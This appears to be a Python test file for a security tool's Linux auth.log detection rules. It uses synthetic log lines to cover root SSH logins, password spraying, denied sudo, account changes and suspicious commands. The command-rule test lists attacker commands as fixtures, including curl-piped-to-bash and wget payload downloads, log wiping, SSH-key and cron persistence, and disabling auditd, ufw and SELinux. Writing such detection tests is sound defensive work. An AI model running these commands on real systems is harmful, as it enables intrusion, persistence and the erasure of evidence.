"""Linux auth.log rules added in v1.4: root SSH login, password spraying, denied sudo, command rules, account changes."""
import os
import sys
import tempfile
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

import config  # noqa: E402
import correlate  # noqa: E402
import normalize  # noqa: E402

ATT = "203.0.113.45"


def _run(lines):
    with tempfile.TemporaryDirectory() as tmp:
        p = os.path.join(tmp, "auth.log")
        with open(p, "w", encoding="utf-8") as f:
            f.write("\n".join(lines) + "\n")
        ev, st = normalize.parse_linux(p, "+00:00", 2026)
    for k, e in enumerate(ev, 1):
        e["event_id"] = f"E{k}"
    correlate.detect(ev, dict(config.DEFAULT_CASE))
    return ev, st


def _sudo(t, user, cmd, host="web01", denied=False):
    mid = "user NOT in sudoers ; " if denied else ""
    return f"Sep 20 {t} {host} sudo[2001]:   {user} : {mid}TTY=pts/0 ; PWD=/home/{user} ; USER=root ; COMMAND={cmd}"


def _login(t, user, ip, host="web01"):
    return f"Sep 20 {t} {host} sshd[1500]: Accepted password for {user} from {ip} port 50000 ssh2"


def _flags(ev):
    return {f for e in ev for f in e["flags"]}


class LinuxRules(unittest.TestCase):
    def test_root_ssh_login_only_from_outside(self):
        ev, _ = _run([_login("09:00:00", "root", ATT), _login("09:05:00", "root", "10.0.0.5")])
        self.assertIn("linux_root_ssh_login", ev[0]["flags"])
        self.assertNotIn("linux_root_ssh_login", ev[1]["flags"])

    def test_password_spray_needs_many_user_names(self):
        spray = [f"Sep 20 09:0{i}:00 web01 sshd[1600]: Failed password for invalid user u{i} from {ATT} port 4000{i} ssh2" for i in range(5)]
        same_user = [f"Sep 20 10:0{i}:00 web01 sshd[1601]: Failed password for bob from 198.51.100.7 port 4100{i} ssh2" for i in range(6)]
        ev, _ = _run(spray + same_user)
        self.assertTrue(all("linux_password_spray" in e["flags"] for e in ev if e["src_ip"] == ATT))
        self.assertFalse(any("linux_password_spray" in e["flags"] for e in ev if e["src_ip"] == "198.51.100.7"))
        self.assertTrue(any("brute_force" in e["flags"] for e in ev if e["src_ip"] == "198.51.100.7"))

    def test_command_rules(self):
        cases = {
            "linux_log_tampering": ["/usr/bin/truncate -s 0 /var/log/auth.log", "/usr/bin/journalctl --vacuum-time=1s",
                                    "/bin/rm -f /var/log/wtmp"],
            "linux_download_exec": ["/bin/sh -c curl -s http://198.51.100.9/x.sh | bash",
                                    "/bin/sh -c wget -q http://198.51.100.9/a -O /tmp/a && chmod +x /tmp/a"],
            "linux_ssh_key_persistence": ["/usr/bin/tee -a /root/.ssh/authorized_keys"],
            "linux_cron_persistence": ["/usr/bin/crontab /tmp/c", "/usr/bin/tee /etc/cron.d/update"],
            "linux_service_persistence": ["/usr/bin/systemctl enable backdoor.service", "/bin/cp /tmp/x.service /etc/systemd/system/"],
            "linux_defense_disabled": ["/usr/bin/systemctl stop auditd", "/usr/sbin/ufw disable", "/usr/sbin/setenforce 0"],
        }
        for flag, cmds in cases.items():
            for c in cmds:
                ev, _ = _run([_sudo("09:00:00", "admin", c)])
                self.assertIn(flag, ev[0]["flags"], c)

    def test_benign_admin_commands_raise_nothing(self):
        benign = ["/usr/bin/apt update", "/usr/bin/tail /var/log/syslog", "/usr/bin/journalctl -u nginx", "/usr/bin/crontab -l",
                  "/usr/bin/systemctl restart nginx", "/usr/bin/systemctl status auditd", "/bin/cat /root/.ssh/authorized_keys",
                  "/usr/bin/less /var/log/auth.log"]
        ev, _ = _run([_sudo(f"09:0{i}:00", "admin", c) for i, c in enumerate(benign)])
        self.assertEqual(_flags(ev), set())

    def test_denied_sudo(self):
        ev, _ = _run([_sudo("09:00:00", "eve", "/bin/bash", denied=True)])
        self.assertEqual(ev[0]["outcome"], "failure")
        self.assertIn("linux_sudo_denied", ev[0]["flags"])

    def test_account_changes(self):
        lines = [
            "Sep 20 08:00:00 web01 useradd[1100]: new user: name=svc11, UID=1801, GID=1801",           # admin routine: no session
            _login("09:00:00", "ubuntu", ATT),
            _sudo("09:01:00", "ubuntu", "/usr/sbin/useradd -m helper"),
            "Sep 20 09:01:01 web01 useradd[1201]: new user: name=helper, UID=1802, GID=1802",
            "Sep 20 09:02:00 web01 usermod[1202]: add 'helper' to group 'sudo'",
            "Sep 20 09:02:00 web01 usermod[1202]: add 'helper' to shadow group 'sudo'",
            "Sep 20 09:03:00 web01 passwd[1203]: pam_unix(passwd:chauthtok): password changed for helper",
            "Sep 20 09:04:00 web01 gpasswd[1204]: user dev added by root to group developers",
        ]
        ev, st = _run(lines)
        by = {(e["event_type"], e["target"]): e["flags"] for e in ev}
        self.assertNotIn("linux_account_created", by[("account_created", "svc11")])
        self.assertIn("linux_account_created", by[("account_created", "helper")])
        self.assertIn("linux_priv_group_add", by[("group_add", "sudo")])
        self.assertNotIn("linux_priv_group_add", by[("group_add", "developers")])
        self.assertIn("linux_password_changed", by[("password_reset", "helper")])
        self.assertEqual(sum(1 for e in ev if e["event_type"] == "group_add"), 2)   # the shadow-group line is not double counted

    def test_new_rules_are_in_families(self):
        lin = correlate.RULE_FAMILIES["Linux"]
        for f in correlate.FLAGS:
            if f.startswith("linux_"):
                self.assertIn(f, lin)


if __name__ == "__main__":
    unittest.main()
